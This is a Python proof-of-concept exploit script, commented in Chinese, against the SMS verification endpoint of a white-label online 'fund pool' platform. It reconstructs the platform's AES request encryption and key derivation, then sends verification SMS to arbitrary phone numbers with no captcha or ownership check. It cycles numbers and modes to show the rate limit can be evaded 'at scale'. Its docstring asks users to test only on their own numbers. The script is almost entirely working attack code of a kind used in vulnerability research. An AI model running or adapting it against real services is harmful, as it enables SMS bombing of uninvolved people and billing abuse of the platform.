#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
WG-lobby 系白标资金盘 /hall/api/member/user/security/createSms
普通会员会话即可对任意合法格式 +86 号码下发短信：
  - 不校验手机号归属
  - 不要求图形/行为验证码、不要求提现密码
  - 频控仅「同一号码 + 同一 create_mode」的秒级短窗口，换号/换场景不受限

用法:
  python3 hall_createsms_arbitrary_phone.py https://<TENANT_HOST> <SESSION_KEY> <UID> [+86-13000000002]
示例:
  python3 hall_createsms_arbitrary_phone.py https://asd.example-tenant.com <SK> 10001 +86-13000000002

注意:
  · 本机有系统代理时必须让代理不生效（脚本已 trust_env=False），否则拿到代理页会造出假 200。
  · 只对自有测试号码发码；不要对真实用户号码刷（无法利用真码且触发风控/计费）。
"""
import base64
import hashlib
import json
import sys
import time
import uuid

import requests
from Crypto.Cipher import AES

requests.packages.urllib3.disable_warnings()

HOST = (sys.argv[1] if len(sys.argv) > 1 else "https://<TENANT_HOST>").rstrip("/")
SESSION_KEY = sys.argv[2] if len(sys.argv) > 2 else "<SESSION_KEY>"
UID = sys.argv[3] if len(sys.argv) > 3 else "<UID>"
PHONE = sys.argv[4] if len(sys.argv) > 4 else "+86-13000000002"

SITE = "1587"          # 本租户；跨租户换成目标 siteCode
CURRENCY = "CNY"       # 该租户启用币种
IV = b"5421698523412578"
DEVICE = str(uuid.uuid4())

PATH_SYS = "/hall/api/gohal/getSysInfo"
PATH_SMS = "/hall/api/member/user/security/createSms"

S = requests.Session()
S.trust_env = False    # 不走系统代理


def get_static_token():
    """匿名取平台公开 staticToken（仅用于对照/判型，本条会员域不需要它做 key）"""
    r = S.get(HOST + PATH_SYS, params={"os_type": 4, "now": int(time.time())},
              headers={"siteCode": SITE, "currency": CURRENCY},
              verify=False, timeout=15)
    r.raise_for_status()
    return r.json().get("data", {}).get("token", "")


def kuid(session_key, uid):
    """会员域信封 key = md5(session_key + uid)[:16]（16B ASCII hex）"""
    return hashlib.md5((session_key + str(uid)).encode()).hexdigest()[:16].encode()


def enc(obj, key):
    """AES-128-CBC + ZeroPadding(补 0x00, 不是 PKCS7) + base64"""
    raw = json.dumps(obj, separators=(",", ":")).encode()
    raw += b"\x00" * (16 - len(raw) % 16)
    return base64.b64encode(AES.new(key, AES.MODE_CBC, IV).encrypt(raw)).decode()


def dec(body, key):
    try:
        raw = base64.b64decode(body)
        out = AES.new(key, AES.MODE_CBC, IV).decrypt(raw).rstrip(b"\x00")
        return out.decode("utf-8", "replace")
    except Exception:
        return None


def create_sms(phone, create_mode=2, scene="bind_phone"):
    key = kuid(SESSION_KEY, UID)
    body = {"phone_number": phone, "create_mode": create_mode, "scene": scene}
    headers = {
        "siteCode": SITE,
        "currency": CURRENCY,
        "token": SESSION_KEY,
        "x-object-id": json.dumps({"uid": str(UID)}, separators=(",", ":")),
        "device": DEVICE,
        "x-version": "9",          # 部分租户精确路径不带该头会 403/13B
        "x-data-mode": "chipher",  # 产品里就是这个拼写
        "Content-Type": "text/plain",
    }
    r = S.post(HOST + PATH_SMS, data=enc(body, key), headers=headers,
               verify=False, timeout=15)
    plain = dec(r.text.strip(), key)
    print(f"[*] POST {PATH_SMS} phone={phone} create_mode={create_mode} scene={scene}")
    print(f"    HTTP {r.status_code} len={len(r.text.strip())}")
    print(f"    raw  : {r.text.strip()[:160]}")
    print(f"    plain: {plain}")
    return r.status_code, plain


def main():
    print("[*] staticToken(匿名) =", get_static_token() or "<EMPTY: siteCode/currency 配错?>")
    key = kuid(SESSION_KEY, UID)
    print("[*] member kuid =", key)

    # 1) 基线：任意合法格式号码单发 → 期望 code=1 发送成功
    sc, plain = create_sms(PHONE, 2, "bind_phone")
    if sc == 200 and plain and '"code":1' in plain.replace(" ", ""):
        print("    -> 成立：会员会话对任意号码无验证码下发短信")

    # 2) 同号同 mode 8s 内重发 → 期望 35001 发送频率过快
    time.sleep(8)
    create_sms(PHONE, 2, "bind_phone")

    # 3) 跨号/跨 create_mode → 期望均 code=1（证明无账号级/日配额）
    for m, p in ((2, "+86-13000000003"), (2, "+86-13000000004"),
                 (6, "+86-13000000006"), (1, "+86-13000000007")):
        time.sleep(2)
        create_sms(p, m, "bind_phone")

    # 4) 格式校验对照：非法号码 → 期望无效手机号（实测 1120）
    time.sleep(2)
    create_sms("+86-12345", 2, "bind_phone")

    # 判据汇总:
    #   单发 code=1 + data.msg="发送成功"      => 无验证码、不校验归属，成立
    #   同号同 mode 回 code=35001/410335001    => 频控存在但只按「号码+场景」短窗口
    #   跨号/跨 mode 均 code=1                 => 无账号级/IP 级/日配额，可规模化


if __name__ == "__main__":
    main()